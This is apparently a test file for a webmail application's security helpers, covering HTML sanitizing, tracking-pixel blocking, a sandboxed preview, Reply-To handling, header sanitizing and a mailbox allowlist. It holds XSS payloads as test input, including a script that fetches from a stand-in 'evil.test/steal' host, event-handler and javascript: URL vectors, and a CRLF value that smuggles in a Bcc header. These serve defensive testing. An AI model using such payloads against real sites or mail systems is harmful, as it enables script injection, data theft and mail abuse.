import assert from "node:assert/strict";
import test from "node:test";
import {
  hasExternalEmailImages,
  isAllowedInboundMailbox,
  sanitizeEmailHtml,
} from "../src/lib/webmail-db.ts";
import {
  formatRfc5322FromHeader,
  sanitizeHeaderValue,
} from "../src/lib/webmail-email.ts";
import {
  buildSandboxedEmailSrcdoc,
  extractReplyRecipient,
  type ClientEmailItem,
} from "../src/scripts/webmail-dom.ts";

test("sanitizeEmailHtml neutralizes XSS vectors and hardens external links", () => {
  const malicious = `
    <div>Hello</div>
    <script>fetch('https://evil.test/steal')</script>
    <svg onload="alert(1)"></svg>
    <img src="javascript:alert(2)" onerror="alert(3)" />
    <a href="javascript:alert(4)">Bad Link</a>
    <a href="https://yektaenergykardo.ir/turbines" target="_top">Specs</a>
  `;

  const clean = sanitizeEmailHtml(malicious);
  assert.ok(!clean.includes("<script"));
  assert.ok(!clean.includes("<svg"));
  assert.ok(!clean.includes("onerror="));
  assert.ok(!clean.includes("javascript:"));
  assert.ok(
    clean.includes(
      'href="https://yektaenergykardo.ir/turbines" target="_blank" rel="noopener noreferrer"',
    ),
  );
});

test("Tracking pixel detection and CSP srcdoc shield block remote images by default", () => {
  const withPixel = `<p>Invoice</p><img src="https://tracker.example/open.gif?id=99" width="1" height="1" />`;
  const clean = sanitizeEmailHtml(withPixel);
  assert.equal(hasExternalEmailImages(clean), true);

  const inlineOnly = `<p>Safe</p><img src="data:image/png;base64,AAAA" />`;
  assert.equal(hasExternalEmailImages(inlineOnly), false);

  const defaultSrcdoc = buildSandboxedEmailSrcdoc(clean, false);
  assert.ok(defaultSrcdoc.includes("img-src data: cid:;"));
  assert.ok(!defaultSrcdoc.includes("https:"));

  const optedInSrcdoc = buildSandboxedEmailSrcdoc(clean, true);
  assert.ok(optedInSrcdoc.includes("img-src data: cid: https: http:;"));
});

test("Website contact inquiry Reply-To extraction prevents spoofing while preserving 1-click reply", () => {
  const formMsg = {
    from_addr: "website-form@yektaenergykardo.ir",
    text_body:
      "Name: Engineer Karimi\nPhone: 09120000000\nReply-To Email: karimi@plant.ir\nTopic: Power\n\nDetails",
  } as ClientEmailItem;

  assert.equal(extractReplyRecipient(formMsg), "karimi@plant.ir");
});

test("RFC 5322 From header formatting strips CRLF injection and quotes special characters", () => {
  assert.equal(
    sanitizeHeaderValue("Subject\r\nBcc: victim@example.com"),
    "Subject Bcc: victim@example.com",
  );
  assert.equal(
    formatRfc5322FromHeader(
      'Yekta Energy, Co. "Kardo"\r\nInjected',
      "info@yektaenergykardo.ir",
    ),
    '"Yekta Energy, Co. \\"Kardo\\" Injected" <info@yektaenergykardo.ir>',
  );
});

test("Inbound mailbox allowlist accepts configured corporate mailboxes and rejects random catch-all spam", async () => {
  const env = {
    DEFAULT_MAILBOX: "info@yektaenergykardo.ir",
    WEBMAIL_USERS: JSON.stringify({
      "power@yektaenergykardo.ir": "pbkdf2$100000$aa$bb",
    }),
  };

  assert.equal(
    await isAllowedInboundMailbox(env, "INFO@yektaenergykardo.ir"),
    true,
  );
  assert.equal(
    await isAllowedInboundMailbox(env, "power@yektaenergykardo.ir"),
    true,
  );
  assert.equal(
    await isAllowedInboundMailbox(env, "random-spam-9921@yektaenergykardo.ir"),
    false,
  );
});
